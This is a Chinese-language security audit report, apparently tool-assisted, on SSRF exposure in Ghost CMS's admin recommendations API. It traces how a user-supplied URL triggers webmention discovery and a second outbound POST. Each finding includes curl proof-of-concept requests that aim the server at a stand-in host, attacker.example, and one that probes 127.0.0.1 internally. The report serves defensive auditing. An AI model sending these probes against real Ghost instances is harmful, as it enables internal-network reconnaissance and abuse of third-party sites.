# 接口审计报告

## 1. 审计入口
- 审计函数：`api.recommendations.add`
- 路由/URL：`POST /ghost/api/admin/recommendations`
- 文件位置：[routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):388
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求头 | `Authorization` | 管理 API 鉴权链 | `Ghost <jwt>` | 是 | 后台 token |
| Cookie | `ghost-admin-api-session` | session 鉴权 | Cookie | 是 | 后台会话 |
| JSON Body | `recommendations[0].title` | `UnsafeData(frame.data)` | 字符串 | 是 | 必填 |
| JSON Body | `recommendations[0].url` | `UnsafeData(frame.data)` | URL | 是 | 必填，核心外联目标 |
| JSON Body | `recommendations[0].one_click_subscribe` | `UnsafeData(frame.data)` | 布尔 | 是 | 可选 |
| JSON Body | `recommendations[0].description` | `UnsafeData(frame.data)` | 可空字符串 | 是 | 可选 |
| JSON Body | `recommendations[0].excerpt` | `UnsafeData(frame.data)` | 可空字符串 | 是 | 可选 |
| JSON Body | `recommendations[0].featured_image` | `UnsafeData(frame.data)` | 可空 URL | 是 | 可选 |
| JSON Body | `recommendations[0].favicon` | `UnsafeData(frame.data)` | 可空 URL | 是 | 可选 |

## 3. 数据流分析
1. 路由位于 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):388：
   `router.post('/recommendations', mw.authAdminApi, http(api.recommendations.add));`
2. 请求经过 `mw.authAdminApi` 完成后台身份认证、授权与中间件处理。
3. endpoint 位于 [recommendations.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/recommendations.js):41，调用 `recommendations.controller.add(frame)`。
4. `RecommendationController.add` 位于 [recommendation-controller.ts](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/recommendations/service/recommendation-controller.ts):43：
   - 从 `frame.data.recommendations[0]` 中取值
   - 通过 `UnsafeData` 将 `url/featured_image/favicon` 解析为 URL 类型
   - 组装 `AddRecommendation`
5. 然后进入 `RecommendationService.addRecommendation()`，见 [recommendation-service.ts](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/recommendations/service/recommendation-service.ts):123。
6. 该函数的关键行为：
   - `Recommendation.create(addRecommendation)` 做字段级校验和标准化
   - `repository.getByUrl(recommendation.url)` 检查重复
   - `repository.save(recommendation)` 存储记录
   - 更新 well-known recommendation 文件
   - 更新 recommendations enabled setting
   - 调用 `this.sendMentionToRecommendation(recommendation)`
7. `sendMentionToRecommendation()` 调用 `mentionSendingService.sendAll({url: wellknownURL, links: [recommendation.url]})`，见 [recommendation-service.ts](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/recommendations/service/recommendation-service.ts):93。
8. `MentionSendingService.sendAll()` 位于 [mention-sending-service.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/mentions/mention-sending-service.js):146：
   - 对每个 `target` 先执行 `discoveryService.getEndpoint(target)`
   - 如果发现 webmention endpoint，再对该 endpoint 发起 `POST`
9. `MentionDiscoveryService.getEndpoint()` 位于 [mention-discovery-service.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/mentions/mention-discovery-service.js):12：
   - 使用 `externalRequest(url.href, ...)` 请求目标站点
   - 解析响应头或 HTML 中的 `rel="webmention"` endpoint
10. 因此，这个接口的真实风险链路是：
    后台用户可控 `recommendation.url` -> 存储 -> 立即触发后台对该 URL 的服务端请求 -> 如发现 endpoint 再向 endpoint 发 POST。

## 4. 漏洞列表

### 漏洞 1: 新增 recommendation 会立即对用户提供的 URL 发起服务端外联，形成后台 SSRF 面
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  提交 recommendation 时，系统会把用户给出的 `url` 作为目标站点执行 webmention discovery。虽然底层外联使用的是 `request-external`，具备私网阻断，但这仍然是一个明确的“用户可控 URL -> 服务端 HTTP 请求”入口。如果 SSRF 防护被绕过，或者系统运行在开发环境，则可被用来探测内网或访问敏感地址。
- 漏洞触发数据流：
  `POST /ghost/api/admin/recommendations` -> `RecommendationController.add()` -> `RecommendationService.addRecommendation()` -> `sendMentionToRecommendation()` -> `MentionSendingService.sendAll()` -> `MentionDiscoveryService.getEndpoint(target)` -> `externalRequest(target.href)`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/recommendations HTTP/1.1
Host: example.com
Authorization: Ghost <valid-admin-token>
Content-Type: application/json

{
  "recommendations": [
    {
      "title": "probe",
      "url": "https://attacker.example/",
      "one_click_subscribe": false
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s \
  -H 'Authorization: Ghost <valid-admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"recommendations":[{"title":"probe","url":"https://attacker.example/","one_click_subscribe":false}]}' \
  https://example.com/ghost/api/admin/recommendations
```
开发环境探测半成品 PoC：
```bash
curl -s \
  -H 'Authorization: Ghost <valid-admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"recommendations":[{"title":"local-probe","url":"http://127.0.0.1:2368/","one_click_subscribe":false}]}' \
  https://example.com/ghost/api/admin/recommendations
```
- 影响：
  可被用于 SSRF 探测、出站请求放大、对第三方站点发起 Ghost 来源请求。
- 利用前提：
  需要后台身份，或后台被 XSS 劫持。
- 现有防护：
  外联走 `request-external`，默认阻止私网地址与重定向到私网。
- 绕过/失败原因分析：
  普通私网地址在生产环境大概率失败；风险重点在 SSRF 绕过与开发环境。

### 漏洞 2: 用户可控 URL 会触发二次外联到发现到的 webmention endpoint
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  不仅会请求用户提供的 `url`，还会根据其响应头/HTML 中的 `rel="webmention"` 自动发现并继续向该 endpoint 发起 POST。这意味着攻击者可以控制第一跳页面和第二跳 endpoint，扩大 Ghost 出站交互面。
- 漏洞触发数据流：
  `recommendation.url` -> `getEndpoint(target)` 获取 HTML/link header -> 解析 endpoint -> `send({source,target,endpoint})` -> `externalRequest.post(endpoint.href, form:{source,target,...})`
- 漏洞触发 URL 参数构造：
```http
POST /ghost/api/admin/recommendations HTTP/1.1
Host: example.com
Authorization: Ghost <valid-admin-token>
Content-Type: application/json

{
  "recommendations": [
    {
      "title": "endpoint-probe",
      "url": "https://attacker.example/page-with-webmention-endpoint",
      "one_click_subscribe": false
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s \
  -H 'Authorization: Ghost <valid-admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"recommendations":[{"title":"endpoint-probe","url":"https://attacker.example/page-with-webmention-endpoint","one_click_subscribe":false}]}' \
  https://example.com/ghost/api/admin/recommendations
```
- 影响：
  攻击者可诱导 Ghost 对其控制的多个 URL 执行 GET/POST，形成更复杂的出站交互图。
- 利用前提：
  需要后台身份，且目标 URL 能返回可解析的 webmention endpoint。
- 现有防护：
  同样依赖 `request-external`。
- 绕过/失败原因分析：
  即使没有 endpoint，第一跳 discovery 请求仍然会发生。

## 5. 待验证点
- 需要验证 `sendMentionToRecommendation()` 是在请求返回前同步触发还是仅在事件循环中异步触发，但无论哪种，出站请求都会发生。
- 需要验证 recommendation repository 是否对同一 URL 的规范化比较足够严格，避免不同 URL 表示法绕过重复检测。
- 需要继续测试 `request-external` 对 recommendation 场景下的 DNS rebinding 与 IPv6 地址变体防护。

## 6. 结论
这是一个明确的后台外联入口。新增 recommendation 时，系统会对用户给出的 URL 执行 webmention discovery，并可能继续向发现的 endpoint 发送 POST。当前安全性高度依赖 `request-external` 的 SSRF 防护是否稳固。
